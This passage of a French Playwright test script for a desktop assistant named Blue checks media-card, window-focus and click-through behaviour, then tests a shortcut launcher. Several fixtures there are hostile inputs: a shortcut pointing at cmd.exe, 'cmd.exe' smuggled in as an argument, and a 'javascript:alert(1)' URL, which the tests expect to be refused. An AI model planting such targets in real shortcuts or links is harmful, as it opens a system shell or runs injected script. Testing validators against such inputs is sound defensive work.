        chk(/Track 1b-B/.test(deltaPassif1B.texte) && !deltaPassif1B.ouvert, '1b.3 : une nouvelle piste atteint la bande sans ouvrir la carte, en moins de 16 s', deltaPassif1B);

        await page.click('#blueIle [data-r="compactO"]');
        await page.waitForFunction(() => window.blue.ile.mode === 'expanded' && window.blue.ile.view === 'apercu', null, { timeout: 6000 });
        await app.evaluate(() => { global.blueEtat.media = [
          { app: 'Spotify', titre: 'Track 1b-B', artiste: 'Artiste B2', etat: 'Playing', courante: false }
        ]; });
        await page.waitForFunction(() => document.querySelector('#blueIle [data-r="apD"]')?.textContent === 'Artiste B2', null, { timeout: 5000 });
        const artiste1B = await page.evaluate(() => ({ artiste: document.querySelector('#blueIle [data-r="apD"]')?.textContent || '', ouvert: document.querySelector('#blueIle').classList.contains('now-playing-ouvert') }));
        chk(artiste1B.artiste === 'Artiste B2' && artiste1B.ouvert, '1b.4 : un changement d’artiste actualise la carte persistante', artiste1B);

        await app.evaluate(() => { global.blueEtat.media = [{ app: 'Spotify', titre: 'En pause', artiste: 'Artiste Pause', etat: 'Paused', courante: true }]; });
        await page.waitForFunction(() => /En pause/.test(document.querySelector('#blueIle [data-r="apMeta"]')?.textContent || ''), null, { timeout: 6000 });
        const pauseOuverte1B = await page.evaluate(() => ({ carte: document.querySelector('#blueIle').classList.contains('now-playing-ouvert'), meta: document.querySelector('#blueIle [data-r="apMeta"]')?.textContent || '' }));
        await page.click('#blueIle [data-r="apFermer"]');
        const pauseFermee1B = await page.evaluate(() => ({ carte: document.querySelector('#blueIle').classList.contains('now-playing-ouvert'), principal: document.querySelector('#blueIle').classList.contains('now-playing') }));
        chk(pauseOuverte1B.carte && /En pause/.test(pauseOuverte1B.meta) && !pauseFermee1B.carte && !pauseFermee1B.principal,
          '1b.5 : une session en pause reste visible carte ouverte, puis quitte la bande à sa fermeture', { pauseOuverte1B, pauseFermee1B });

        await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); });
        chk(!errs.length, 'aucune erreur de script dans --only-1b', errs);
        console.log('erreurs :', errs);
        console.log('\n' + ok + ' succès · ' + ko + ' échec(s)');
        return;
      }
      await app.evaluate(() => { global.blueEtat.media = [{ app: 'Spotify', titre: 'Track A — un titre suffisamment long pour dépasser vingt-quatre caractères', artiste: 'Artiste Premier', etat: 'Playing', courante: true, suite: ['Track B — le titre suivant reste lisible sans recréer la carte'] }]; global.blueEtat.windows = []; });
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.etats.forceHidden(); });
      await page.evaluate(() => window.blueBureau.diapos());
      await page.waitForFunction(() => { const b = document.querySelector('#blueIle .blue-direct-t'); return b && /Track A/.test(b.textContent); }, null, { timeout: 12000 });
      await attendre(7400);
      const bande1A = await page.evaluate(() => ({ texte: document.querySelector('#blueIle .blue-direct-t')?.textContent || '', largeur: document.querySelector('#blueIle')?.getBoundingClientRect().width || 0, principal: document.querySelector('#blueIle').classList.contains('now-playing') }));
      chk(/Track A/.test(bande1A.texte) && /Artiste Premier/.test(bande1A.texte) && bande1A.largeur >= 319 && bande1A.largeur <= 320 && bande1A.principal,
        '1a.1 : titre et artiste au-delà de 24 caractères restent en bande principale, élargie à 320 px, sans rotation après 7 s', bande1A);

      const logAvant1A = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-log > .blue-rep').length);
      await page.click('#blueIle [data-r="compactO"]');
      await page.waitForFunction(() => window.blue.ile.mode === 'expanded' && window.blue.ile.view === 'apercu', null, { timeout: 6000 });
      await page.waitForFunction(() => document.querySelector('#blueIle').getBoundingClientRect().width >= 419, null, { timeout: 3000 });
      const carteClic1A = await page.evaluate(() => ({ largeur: document.querySelector('#blueIle').getBoundingClientRect().width, view: window.blue.ile.view, log: document.querySelectorAll('#blueIle .blue-log > .blue-rep').length, ferme: !document.querySelector('#blueIle [data-r="apFermer"]').hidden }));
      await page.mouse.move(700, 400); await attendre(1200);
      const reste1A = await page.evaluate(() => window.blue.ile.mode === 'expanded' && window.blue.ile.view === 'apercu');
      chk(carteClic1A.largeur >= 419 && carteClic1A.largeur <= 420 && carteClic1A.view === 'apercu' && carteClic1A.log === logAvant1A && carteClic1A.ferme && reste1A,
        '1a.2 : le clic ouvre la carte Now Playing de 420 px sans ajouter au fil; elle reste ouverte après mouseleave', { carte: carteClic1A, reste: reste1A });
      await page.focus('#blueIle [data-media-action="bascule"]'); await page.keyboard.press('Escape');
      const echapAvant1A = await page.evaluate(() => ({ replie: window.blue.ile.mode === 'compact', focus: document.activeElement === document.querySelector('#blueIle [data-r="compactO"]') }));

      await page.evaluate(() => { window.__urgence1A = window.blue.enDirect({ id: 'urgent-test-1a', texte: 'Rappel urgent' }); });
      await page.waitForFunction(() => window.blue.ile.mode === 'compact', null, { timeout: 5000 });
      await attendre(700);
      const priorite1A = await page.evaluate(() => ({ principal: document.querySelector('#blueIle .blue-direct-t')?.textContent || '', pastille: document.querySelector('#blueIle [data-r="pastille"]')?.getAttribute('aria-label') || '', visible: document.querySelector('#blueIle').classList.contains('a-pastille') }));
      chk(/Rappel urgent/.test(priorite1A.principal) && /Track A/.test(priorite1A.pastille) && priorite1A.visible,
        '1a.3 : un signal urgent prend la bande principale et Now Playing passe en pastille', priorite1A);
      await page.click('#blueIle [data-r="pastille"]');
      await page.waitForFunction(() => window.blue.ile.mode === 'expanded' && window.blue.ile.view === 'apercu', null, { timeout: 5000 });
      const memeSuivant1A = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-media-action="suivant"]'); b.focus(); window.__focusSuivant1A = b; return !!b; });
      await page.keyboard.press('Enter');
      await page.waitForFunction(() => /Track B/.test(document.querySelector('#blueIle [data-r="apT"]')?.textContent || ''), null, { timeout: 7000 });
      const suivant1A = await page.evaluate(() => ({ memeNoeud: document.activeElement === window.__focusSuivant1A && window.__focusSuivant1A.isConnected, view: window.blue.ile.view, log: document.querySelectorAll('#blueIle .blue-log > .blue-rep').length, artiste: document.querySelector('#blueIle [data-r="apD"]')?.textContent || '' }));
      const memePause1A = await page.evaluate(() => { const b = document.querySelector('#blueIle [data-media-action="bascule"]'); b.focus(); window.__focusPause1A = b; return !!b; });
      await page.keyboard.press('Enter');
      await page.waitForFunction(() => /En pause/.test(document.querySelector('#blueIle [data-r="apMeta"]')?.textContent || '') && document.querySelector('#blueIle [data-media-action="bascule"]')?.getAttribute('aria-label') === 'Reprendre', null, { timeout: 7000 });
      const pause1A = await page.evaluate(() => ({ memeNoeud: document.activeElement === window.__focusPause1A && window.__focusPause1A.isConnected, view: window.blue.ile.view, log: document.querySelectorAll('#blueIle .blue-log > .blue-rep').length, meta: document.querySelector('#blueIle [data-r="apMeta"]')?.textContent || '', action: document.querySelector('#blueIle [data-media-action="bascule"]')?.getAttribute('aria-label') || '', icone: document.querySelector('#blueIle [data-media-action="bascule"]')?.dataset.icone || '' }));
      chk(memeSuivant1A && suivant1A.memeNoeud && suivant1A.view === 'apercu' && /Artiste Premier/.test(suivant1A.artiste)
        && memePause1A && pause1A.memeNoeud && pause1A.view === 'apercu' && /En pause/.test(pause1A.meta) && pause1A.action === 'Reprendre' && pause1A.icone === 'lecture' && pause1A.log === logAvant1A,
        '1a.4 : Suivant et Pause mettent à jour les métadonnées en place, sans fermer ni perdre le focus', { suivant: suivant1A, pause: pause1A });
      await page.click('#blueIle [data-r="apFermer"]');
      await page.waitForFunction(() => window.blue.ile.mode === 'compact', null, { timeout: 5000 });
      const croix1A = await page.evaluate(() => window.blue.ile.mode === 'compact');
      const pauseRetiree1A = await page.evaluate(() => !document.querySelector('#blueIle').classList.contains('now-playing') && !document.querySelector('#blueIle').classList.contains('now-playing-ouvert'));
      await page.evaluate(() => window.__urgence1A.finir());
      await page.evaluate(() => window.__urgence1A.finir());
      chk(croix1A && pauseRetiree1A && echapAvant1A.replie && echapAvant1A.focus,
        '1a.5 : la croix ferme la carte et retire la pause de la bande; Échap rend le focus à la bande', { croix: croix1A, pauseRetiree: pauseRetiree1A, echap: echapAvant1A });
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); });
      chk(!errs.length, 'aucune erreur de script dans --only-1a', errs);
      console.log('erreurs :', errs);
      console.log('\n' + ok + ' succès · ' + ko + ' échec(s)');
      return;
    }
    if (!ONLY_0A3 && !ONLY_0B && !ONLY_1A && !ONLY_1B && !ONLY_1C) {
    await page.evaluate(() => { sessionStorage.setItem('blue.bureau.coucou', '1'); /* l'accord pour l'IA se donne par une carte dans l'île depuis le 02/12/2026 : donné d'avance, comme le font les vérifications web ; LE CONSENTEMENT DANS L'ÎLE le vérifie à part */ localStorage.setItem('blue.bureau.ia.accord', '1'); });
    /* les notifications du système qu'il a montrées (et de quoi en cliquer une), notées en essai */
    var notes = () => app.evaluate(() => (global.blueEtat.notifications || []).slice());
    var reps = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
    /* la phrase dite en entier, et Blue de nouveau à l'écoute (le champ rendu) */
    var ditEnEntier = async re => { await page.waitForFunction(s => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => new RegExp(s).test(x.textContent)), re.source, { timeout: 10000 }).catch(() => {}); await page.waitForFunction(() => !document.getElementById('blueQ').disabled && !window.blue.ile.engine.parle, null, { timeout: 8000 }).catch(() => {}); await attendre(400); };

    console.log('═══ LES RAPPELS MANQUÉS PENDANT QUE BLUE ÉTAIT FERMÉ');
    /* au démarrage, le processus principal les garde jusqu'à ce que la page écoute (après Blue.monter), puis les
       donne : une seule notification, un seul signal, avec de quoi les reporter */
    await ditEnEntier(/^Pendant votre absence/);
    const auDemarrage = (await reps()).filter(t => /arroser les plantes|appeler le garage/.test(t)), notesDemarrage = (await notes()).map(x => x.corps);
    chk(auDemarrage.length === 1 && /^Pendant votre absence :\n• arroser les plantes, (hier )?à \d\d:\d\d\n• appeler le garage, (hier )?à \d\d:\d\d/.test(auDemarrage[0]) && notesDemarrage.length === 1 && notesDemarrage[0] === 'Pendant votre absence : arroser les plantes ; appeler le garage' && lesRappels().length === 0,
      'deux rappels manqués pendant que Blue était fermé : au démarrage, une seule notification, et Blue les dit en une fois, la page à l\'écoute', { auDemarrage, notesDemarrage, reste: lesRappels() });
    await page.evaluate(() => window.blue.fermer()); await attendre(800);

    console.log('═══ LA FENÊTRE');
    const fen = await app.evaluate(({ BrowserWindow, screen }) => { const w = BrowserWindow.getAllWindows()[0], b = w.getBounds(), wa = screen.getPrimaryDisplay().workArea; return { fond: w.getBackgroundColor(), premierPlan: w.isAlwaysOnTop(), haut: b.y === wa.y, centre: Math.abs(b.x + b.width / 2 - (wa.x + wa.width / 2)) <= 1, traverse: global.blueEtat.traverse }; });
    chk(/^#0{6,8}$/.test(fen.fond) && fen.premierPlan && fen.haut && fen.centre, 'une fenêtre transparente, toujours au premier plan, en haut au centre de l\'écran', fen);
    chk(fen.traverse === true, 'au repos, les clics la traversent', fen);
    /* l'île ouverte (600 × 340 au plus depuis le 01/12/2026, le propriétaire trouvant le chat trop long ; 390 avant ; 60 de
       plus le temps d'une carte qui attend) et Blue qui dépasse tiennent dans la fenêtre : à 440 px de haut, le bas de la
       discussion et son champ étaient coupés */
    const tient = await page.evaluate(() => { const i = window.blue.ile, b = window.Blue && i; if (!b) return null; const v = i.view; i.view = 'prompt'; const m = i.mode; i.mode = 'expanded'; i.updateTargets(); const r = { w: i.w.target, h: i.h.target, W: innerWidth, H: innerHeight }; i.mode = m; i.view = v; i.updateTargets(); return r; });
    /* (02/12/2026) la fenêtre couvre l'écran de travail en haut comme posée, pour que Blue vole sans saut d'un mode à
       l'autre : plus de « sans marge de trop » */
    chk(tient && tient.h <= 340 && tient.w <= tient.W && tient.h + 60 + 60 <= tient.H, 'l\'île ouverte pour parler (300 de haut au plus depuis le 02/12/2026, 60 de plus pour une carte) et Blue qui dépasse tiennent dans la fenêtre du bureau, qui couvre l\'écran de travail', tient);
    const W = await page.evaluate(() => innerWidth);
    /* le processus principal lit aussi le vrai curseur (toutes les 40 ms) et
       l'envoie s'il bouge : on redonne la position voulue jusqu'à l'état
       attendu, 5 s au plus (sur macOS en CI, le vrai curseur passait entre-temps) */
    const viser = async (p, voulu) => { let v; for (let n = 0; n < 25 && v !== voulu; n++) { await app.evaluate(({ BrowserWindow }, p) => BrowserWindow.getAllWindows()[0].webContents.send('curseur', p), p); await attendre(200); v = await app.evaluate(() => global.blueEtat.traverse); } return v; };
    /* caché, Blue n'a plus de hauteur (le propriétaire, 01/12/2026 : sa lèvre et sa bande passaient devant le champ de
       recherche d'une application ; « 3. Invisible, comme Mochi sur PC ») : le haut de l'écran reste à l'application de
       dessous ; un curseur qui ne fait qu'y passer ne donne pas les clics à Blue ; s'il s'y tient, Blue sort et les prend */
    await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.etats.forceHidden(); }); await attendre(600);
    const cacheF = await page.evaluate(() => { const i = window.blue.ile; return { mode: i.mode, haut: Math.round(i.h.target), levre: !!document.querySelector('#blueIle .blue-levre') }; });
    const prises0 = await app.evaluate(() => global.blueEtat.prises);
    await app.evaluate(({ BrowserWindow }, p) => { const w = BrowserWindow.getAllWindows()[0].webContents; w.send('curseur', p); w.send('curseur', { x: -1e4, y: -1e4 }); }, { x: W / 2, y: 4 });
    await attendre(900);
    const passe = await app.evaluate(() => ({ prises: global.blueEtat.prises, traverse: global.blueEtat.traverse })), modePasse = await page.evaluate(() => window.blue.ile.mode);
    const surBlue = await viser({ x: W / 2, y: 4 }, false);
    const sorti = await page.evaluate(() => { const i = window.blue.ile; return { mode: i.mode, cible: Math.round(i.w.target) + '×' + Math.round(i.h.target) }; });
    const loin = await viser({ x: -1e4, y: -1e4 }, true);
    chk(cacheF.mode === 'hidden' && cacheF.haut === 0 && !cacheF.levre && typeof prises0 === 'number' && passe.prises === prises0 && passe.traverse === true && modePasse === 'hidden'
      && surBlue === false && sorti.mode === 'compact' && sorti.cible === '240×32' && loin === true,
      'caché, Blue ne montre rien en haut de l\'écran et laisse les clics à l\'application de dessous ; un curseur qui passe ne le réveille pas ; s\'il s\'y tient, la bande sort (240 × 32) et prend les clics ; parti, ils traversent de nouveau', { cacheF, prises0, passe, modePasse, surBlue, sorti, loin });
    /* au repos (01/12/2026, l'idée 20 de la page « Mochi et Oleo » : « super sur cette base apportes des amélioration à
       blue ») : si la personne choisit « lui seul » dans Personnaliser, une toute petite île de 80 × 24 reste en haut ; elle
       se voit, donc elle garde les clics dès que le curseur y est (un clic l'ouvre), sans attendre que la bande sorte ;
       ailleurs en haut de l'écran, les clics restent à l'application de dessous */
    await page.evaluate(() => { window.blue.etats.forceHidden(); window.blue.regler({ repos: 'lui' }); }); await attendre(900);
    const reposB = await page.evaluate(() => { const i = window.blue.ile, r = document.getElementById('blueIle').getBoundingClientRect(); return { mode: i.mode, cible: Math.round(i.w.target) + '×' + Math.round(i.h.target), rect: Math.round(r.width) + '×' + Math.round(r.height) }; });
    const surPetite = await page.evaluate(() => { const i = window.blue.ile; window.blue.curseur(innerWidth / 2, 12); const a = { sur: !!i.surRepos, dedans: !!i.inside, mode: i.mode }; window.blue.curseur(innerWidth / 2 + 200, 12); a.aCote = !!i.surRepos; window.blue.curseur(-1e4, -1e4); return a; });
    const prisR = await viser({ x: W / 2, y: 12 }, false);
    const loinR = await viser({ x: -1e4, y: -1e4 }, true);
    await page.evaluate(() => { window.blue.regler({ repos: 'rien' }); window.blue.etats.forceHidden(); }); await attendre(600);
    const sansRepos = await page.evaluate(() => { const i = window.blue.ile; return Math.round(i.w.target) + '×' + Math.round(i.h.target); });
    /* les choix « Au repos » : dans l'onglet Thème de Personnaliser, au panneau des réglages depuis le 03/12/2026 (plus
       dans l'île) ; « Bande fixée » est le nom de la bande toujours là */
    reposB.choix = await page.evaluate(() => { window.blue.panneau('apparence'); const o = document.querySelector('.blue-panneau [data-onglet="theme"]'); if (o) o.click(); const l = [...document.querySelectorAll('.blue-panneau [data-regle="repos"]')].map(b => b.getAttribute('aria-label')).join('|'); window.blue.panneau(false); return l; });
    chk(reposB.mode === 'hidden' && reposB.cible === '80×24' && reposB.rect === '80×24' && reposB.choix === 'Rien|Lui seul|L\'heure|Prochain rendez-vous|Bande fixée' && surPetite.sur && !surPetite.dedans && surPetite.mode === 'hidden' && !surPetite.aCote
      && prisR === false && loinR === true && sansRepos === '176×0',
      'au repos, si on le choisit (« lui seul »), une toute petite île de 80 × 24 reste en haut : elle garde les clics dès que le curseur y est, pas à côté ; « rien » la retire', { reposB, surPetite, prisR, loinR, sansRepos });
    /* son bouton dans la barre des tâches (le propriétaire, 27/11/2026 : « quand j'ouvre WhatsApp … il est bien sur la barre
       de tâche ») : un clic dessus donne le focus à la fenêtre sans que le curseur soit sur Blue, et Blue s'ouvre ; un clic sur
       Blue lui-même ne l'ouvre pas en plus. La barre de Windows est simulée ici : le focus est émis sur la fenêtre, le bouton
       ne répondant en essai que le temps de cette partie (blueEtat.barreEssai) */
    const focusBarre = () => app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); w.emit('focus'); return true; });
    await app.evaluate(() => { global.blueEtat.barreEssai = true; });
    await page.evaluate(() => window.blue.fermer()); await attendre(800);
    const modeAvant = await page.evaluate(() => window.blue.ile.mode);
    await focusBarre();
    await page.waitForFunction(() => window.blue.ile.mode === 'expanded', null, { polling: 100, timeout: 4000 }).catch(() => {});
    const parBarre = await page.evaluate(() => window.blue.ile.mode);
    await page.evaluate(() => window.blue.fermer()); await attendre(800);
    const surLui = await viser({ x: W / 2, y: 4 }, false); await focusBarre(); await attendre(900);
    const parLui = await page.evaluate(() => window.blue.ile.mode);
    await viser({ x: -1e4, y: -1e4 }, true);
    await app.evaluate(() => { global.blueEtat.barreEssai = false; });
    await page.evaluate(() => window.blue.fermer()); await attendre(600);
    chk(modeAvant !== 'expanded' && parBarre === 'expanded' && surLui === false && parLui !== 'expanded',
      'son bouton dans la barre des tâches, quand il est réglé : un clic dessus (la fenêtre prend le focus, le curseur ailleurs) ouvre Blue ; un clic sur Blue lui-même ne l\'ouvre pas en plus', { modeAvant, parBarre, surLui, parLui });
    /* le propriétaire, 01/12/2026, devant sa zone de notification : « je préfère que blue soit uniquement [là] plutôt que
       dans la barre de tâche quand il tourne » : plus de bouton dans la barre des tâches ; « barreDesTaches » dans blue.json
       le rend, sous Windows seul (ce que le processus principal décide, pour chaque système) */
    const barre = await app.evaluate(() => { const b = global.blueEtat.barreDe; return typeof b === 'function' ? [b('win32', {}), b('win32', { barreDesTaches: true }), b('win32', { barreDesTaches: 'oui' }), b('linux', { barreDesTaches: true }), b('darwin', {})] : null; });
    chk(!!barre && barre.join() === 'false,true,false,false,false', 'pas de bouton dans la barre des tâches quand il tourne : son icône près de l\'horloge suffit ; « barreDesTaches » dans blue.json le rend, sous Windows seul', barre);
    /* la personne clique dans une autre application (le propriétaire, 27/11/2026 : l'île ne se replie plus d'elle-même ; elle
       se replie quand on clique ailleurs, comme une fenêtre qui passe derrière) : la fenêtre perd le focus, l'île ouverte se
       replie ; épinglée, elle reste. La perte du focus est émise sur la fenêtre, le repli ne répondant en essai que le temps
       de cette partie (blueEtat.repliEssai) */
    const perteFocus = () => app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); w.emit('blur'); return true; });
    await app.evaluate(() => { global.blueEtat.repliEssai = true; });
    await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.ouvrir(); });
    await page.waitForFunction(() => window.blue.ile.mode === 'expanded', null, { polling: 100, timeout: 4000 }).catch(() => {});
    await perteFocus(); await page.waitForFunction(() => window.blue.ile.mode !== 'expanded', null, { polling: 100, timeout: 4000 }).catch(() => {});
    const apresClicAilleurs = await page.evaluate(() => window.blue.ile.mode);
    await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    await perteFocus(); await attendre(800);
    const epinglee = await page.evaluate(() => window.blue.ile.mode);
    await app.evaluate(() => { global.blueEtat.repliEssai = false; });
    await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(600);
    chk(apresClicAilleurs !== 'expanded' && epinglee === 'expanded', 'un clic dans une autre application (la fenêtre perd le focus) replie l\'île ouverte ; épinglée, elle reste ouverte', { apresClicAilleurs, epinglee });

    console.log('═══ LES FICHIERS, APRÈS LEUR CARTE');
    await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    var dire = async q => {
      /* la personne ouvre d'abord la discussion si elle ne l'est pas : depuis le 29/11/2026, un signal reçu l'île repliée
         s'ouvre en alerte, qui se replie seule (avant, il laissait la discussion ouverte) */
      await page.evaluate(() => { const i = window.blue.ile; if (i.mode !== 'expanded' || i.view !== 'prompt') window.blue.ouvrir(); });
      const n = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await page.fill('#blueQ', q); await page.press('#blueQ', 'Enter');
      await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !document.getElementById('blueQ').disabled, n, { timeout: 10000 }).catch(() => {});
      await attendre(700);
      /* la réponse se lit une fois écrite : le champ revient dès qu'elle commence, et sous Windows, en CI (14/11/2026), une
         phrase longue s'écrivait encore 0,7 s plus tard (le carnet de bord, lu à moitié) ; on attend qu'il ait fini, 15 s au plus */
      await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { polling: 100, timeout: 15000 }).catch(() => {});
      return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
    };
    /* la carte de la dernière réponse : ses boutons n'arrivent qu'une fois sa phrase écrite ; on les attend, puis on clique
       l'élément lui-même (un clic à des coordonnées tombait parfois à côté pendant que l'île grandissait, en CI sous Linux) */
    var confirmer = async () => { const ok = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null); if (ok) await ok.evaluate(b => b.click()); await attendre(1500);
      /* la réponse se lit une fois écrite : sous Windows, en CI (13/11/2026), la corbeille a pris plus que cette seconde et demie,
         et « C'est » a été lu au milieu de sa frappe ; tant que la carte écrit ou que Blue parle, on attend, six secondes au plus */
      await page.waitForFunction(() => { const q = document.getElementById('blueQ'), b = window.blue; return !!q && !q.disabled && !(b && b.ile && b.ile.engine.parle); }, null, { polling: 100, timeout: 6000 }).catch(() => {});
      return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''); };
    }
    if (ONLY_0A3) {
      ok = 0; ko = 0;
      console.log('═══ SOUS-LOT 0A.3 : IDENTIFIANTS, REVALIDATION ET LANCEMENT DES RACCOURCIS');
      const rac = (nom, ext, target, argumentsLnk) => {
        const chemin = path.join(bureauEssai, nom + ext);
        fs.writeFileSync(chemin, ext === '.url' ? '[InternetShortcut]\nURL=' + target : 'raccourci factice');
        return { Name: nom, Path: chemin, Target: target, Arguments: argumentsLnk || '' };
      };
      const alpha = rac('Alpha', '.lnk', 'C:\\Apps\\alpha.exe'), beta = rac('Beta', '.url', 'https://example.test/');
      await app.evaluate(() => { global.blueEtat.windows = []; global.blueEtat.lances = []; });
      const publicDesktop03 = path.join(tmp, 'Public', 'Desktop'); fs.mkdirSync(publicDesktop03, { recursive: true });
      const alphaPublic = { Name: 'Alpha', Path: path.join(publicDesktop03, 'Alpha.lnk'), Target: 'C:\\Apps\\alpha-public.exe' };
      fs.writeFileSync(alphaPublic.Path, 'raccourci public factice');
      await app.evaluate((e, x) => { global.blueEtat.startApps = []; global.blueEtat.raccourcisBureau = x.items; global.blueEtat.attenteApp = 5000; global.blueEtat.fenetres = []; process.env.PUBLIC = x.publicDir; }, { items: [alpha, beta, alphaPublic], publicDir: path.join(tmp, 'Public') });
      const liste03 = () => page.evaluate(() => window.bureau.windows.apps());
      const ouvrir03 = (id, nom) => page.evaluate(async x => { try { return await window.bureau.windows.lancerApp(x.id, x.nom); } catch (e) { return { erreur: String(e && e.message || e) }; } }, { id, nom });
      const journal03 = () => app.evaluate(() => ({ windows: (global.blueEtat.windows || []).slice(), lances: (global.blueEtat.lances || []).slice() }));
      const idDeChemin03 = p => 'blue-desktop:' + require('crypto').createHash('sha256').update(path.win32.resolve(p).toLowerCase()).digest('hex').slice(0, 32);
      const ids03 = { Alpha: idDeChemin03(alpha.Path), AlphaPublic: idDeChemin03(alphaPublic.Path), Beta: idDeChemin03(beta.Path) };
      const initial03 = await liste03();
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [alphaPublic, beta, alpha]);
      const renversee03 = await liste03();
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [alphaPublic, beta, alpha, rac('Gamma', '.lnk', 'C:\\Apps\\gamma.exe')]);
      const ajoute03 = await liste03();
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [beta]);
      const retire03 = await liste03();
      const lanceRetire03 = await ouvrir03(ids03.Alpha, 'Alpha');
      const alphaIds03 = l => l.filter(x => x.nom === 'Alpha').map(x => x.id).sort();
      chk(ids03.Alpha !== ids03.AlphaPublic && initial03.length === 3 && alphaIds03(initial03).length === 2 && alphaIds03(renversee03).join() === [ids03.Alpha, ids03.AlphaPublic].sort().join()
        && alphaIds03(ajoute03).join() === [ids03.Alpha, ids03.AlphaPublic].sort().join() && renversee03.find(x => x.nom === 'Beta')?.id === ids03.Beta
        && ajoute03.find(x => x.nom === 'Beta')?.id === ids03.Beta && !retire03.some(x => x.nom === 'Alpha') && retire03.find(x => x.nom === 'Beta')?.id === ids03.Beta && /catalogue Windows/.test(lanceRetire03.erreur || ''),
        '0A.3a : les IDs restent stables malgré permutation, ajout et retrait, même pour deux raccourcis homonymes; le lancement revalide le catalogue', { ids03, initial03, renversee03, ajoute03, retire03, lanceRetire03 });

      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [alpha, beta, alphaPublic]);
      reglage({ applicationsRefusees: [ids03.Alpha] });
      const refuse03 = await ouvrir03(ids03.Alpha, 'Alpha');
      chk(/retir.{0,3} l['’]acc/.test(refuse03.erreur || ''), '0A.3a : applicationsRefusees suit l’ID stable après réordonnancement', refuse03);
      reglage();

      const debut03 = Date.now(), lanceLnk03 = await ouvrir03(ids03.Alpha, 'Alpha'), dureeLnk03 = Date.now() - debut03;
      const lanceUrl03 = await ouvrir03(ids03.Beta, 'Beta');
      chk(lanceLnk03.fenetre === null && lanceUrl03.fenetre === null && dureeLnk03 < 1000,
        '0A.3d : un .lnk et un .url dont le titre ne peut être déduit du raccourci répondent sans faux échec ni attente', { lanceLnk03, lanceUrl03, dureeLnk03 });

      const store03 = rac('Application Store', '.lnk', ''), idStore03 = idDeChemin03(store03.Path);
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [store03]);
      const storeListe03 = await liste03(), storeLance03 = await ouvrir03(idStore03, 'Application Store');
      chk(storeListe03.some(x => x.id === idStore03) && storeLance03.fenetre === null && !storeLance03.erreur,
        '0A.3a : un raccourci Store/UWP canonique sans TargetPath est listé et lancé de façon cohérente', { storeListe03, storeLance03 });

      const hors = path.join(tmp, 'Alpha.lnk'); fs.writeFileSync(hors, 'raccourci factice');
      const avantHors03 = await journal03();
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [{ Name: 'Hors Bureau', Path: hors, Target: 'C:\\Apps\\safe.exe' }]);
      const horsListe03 = await liste03(), horsLance03 = await ouvrir03(idDeChemin03(hors), 'Hors Bureau'), apresHors03 = await journal03();
      chk(/sort du Bureau/.test(horsLance03.erreur || '') && JSON.stringify(avantHors03) === JSON.stringify(apresHors03),
        '0A.3c : le chemin canonique refuse un raccourci hors des deux Bureaux sans fausse trace de lancement', { horsListe03, horsLance03, avantHors03, apresHors03 });

      const sensible = rac('Outil système', '.lnk', 'C:\\Windows\\System32\\cmd.exe');
      const idSensible03 = idDeChemin03(sensible.Path), avantSensible03 = await journal03();
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [sensible]);
      const sensibleListe03 = await liste03(), sensibleLance03 = await ouvrir03(idSensible03, 'Outil système'), apresSensible03 = await journal03();
      chk(!sensibleListe03.some(x => x.nom === 'Outil système') && /catalogue Windows/.test(sensibleLance03.erreur || '')
        && JSON.stringify(avantSensible03) === JSON.stringify(apresSensible03),
        '0A.3c : son propre ID sensible est exclu et son lancement refusé sans fausse trace', { sensibleListe03, sensibleLance03, avantSensible03, apresSensible03 });

      const argumentsSensible03 = rac('Argument sensible', '.lnk', 'C:\\Apps\\safe.exe', 'cmd.exe');
      const idArguments03 = idDeChemin03(argumentsSensible03.Path);
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [argumentsSensible03]);
      const argumentsListe03 = await liste03(), argumentsLance03 = await ouvrir03(idArguments03, 'Argument sensible');
      chk(!argumentsListe03.some(x => x.nom === 'Argument sensible') && /catalogue Windows/.test(argumentsLance03.erreur || ''),
        '0A.3c : les arguments sensibles d’un .lnk sont exclus du catalogue et du lancement', { argumentsListe03, argumentsLance03 });

      const javascript03 = rac('URL script', '.url', 'javascript:alert(1)'), vide03 = rac('URL vide', '.url', '');
      await app.evaluate((e, x) => { global.blueEtat.raccourcisBureau = x; }, [javascript03, vide03]);
      const urlListe03 = await liste03(), urlJsId03 = idDeChemin03(javascript03.Path), urlVideId03 = idDeChemin03(vide03.Path);
      const avantUrl03 = await journal03(), urlJsLance03 = await ouvrir03(urlJsId03, 'URL script'), urlVideLance03 = await ouvrir03(urlVideId03, 'URL vide'), apresUrl03 = await journal03();
